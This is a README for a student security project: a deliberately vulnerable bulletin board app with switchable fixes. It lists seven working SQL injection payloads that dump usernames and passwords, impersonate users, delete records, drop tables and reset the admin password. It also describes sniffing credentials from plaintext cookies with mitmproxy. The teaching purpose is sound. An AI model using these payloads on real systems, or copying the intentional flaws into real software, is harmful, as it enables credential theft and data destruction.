# Group Project - Monitor a Web App and Detect Attacks

Final project for CS 457/557 exploring how to attack and defend a small web application environment.

## BBS (Bulletin Board System)
The basic bulletin board app is implemented.
Build with `docker compose build` and run with `docker compose up`

### Database Schema
Store posts in db as
id (pk), uid (fk -> users.id), content

Store users in db as
id (pk), username, password

### Vulnerabilities
The username and password are stored in a plaintext cookie, which makes MitM attacks
easy. 

The post creation process is subject to SQL injection.

## SQL Injection Demonstration and Prevention  
`CWE-89: Improper Neutralization of Special Elements used in an SQL Command`

The `/post` endpoint is vulnerable to SQL injection when `FIX_SQLI` is set to `FALSE` (default).

#### Test Payloads (Submit via `/post` while logged in)
1. **Exfiltrate `users` table into the public message board:**
   ```sql
   hello'); INSERT INTO posts (uid, content) SELECT id, username || ':' || password FROM users; --

2. **Post a message as someone else:**
    ```sql
    This account is hacked'); UPDATE posts SET uid = (SELECT id FROM users WHERE username = 'bob') WHERE id = (SELECT MAX(id) FROM posts); -- 

3. **Delete a specific post by ID:**
    ```sql
    ok'); DELETE FROM posts WHERE id = 1; --

4. **Delete a specific user and their posts:**
    ```sql
    ok'); DELETE FROM posts WHERE uid = (SELECT id FROM users WHERE username = 'bob'); DELETE FROM users WHERE username = 'bob'; --

5. **Drop the posts table:**
    ```sql
    bye'); DROP TABLE posts; --

6. **Drop the users table:**
    ```sql
    bye'); DROP TABLE users CASCADE; --

7. **Second order SQLI attack using username:**
    ```sql
    x' UNION SELECT id FROM users WHERE username='admin' --
    or
    a'; UPDATE users SET password='hacked' WHERE username='admin'; SELECT 1; --
    
### Mitigation
Setting `FIX_SQLI` to `TRUE` uses safe versions of the post function that are immune to SQL injection. 
This is achieved using parameterized queries.

## MitM Credential Stealing Demonstration and Mitigation
Usernames and passwords are sent in cleartext when `SECURE_AUTH` is set to `FALSE` (default).

### Demonstration
The "attacker" connects to the mitmproxy instance on port 8001, and can inspect all traffic
on port 8000. The normal HTTP endpoint is on 5080, and the HTTPS endpoint is on 5443.
MitM proxy will respond to HTTP and HTTPS, but it will have the wrong certificate.

Inspecting any authenticated connection to the server will reveal the user's credentials in
plaintext in the cookies.

### Mitigation
Setting `SECURE_AUTH` to `TRUE` passes a salted hash of the password that expires every 5 minutes.
This does not entirely prevent session stealing, but it limits it to a given period of time.
Using TLS, a user can verify that they are on the legitimate site by checking the certificate.
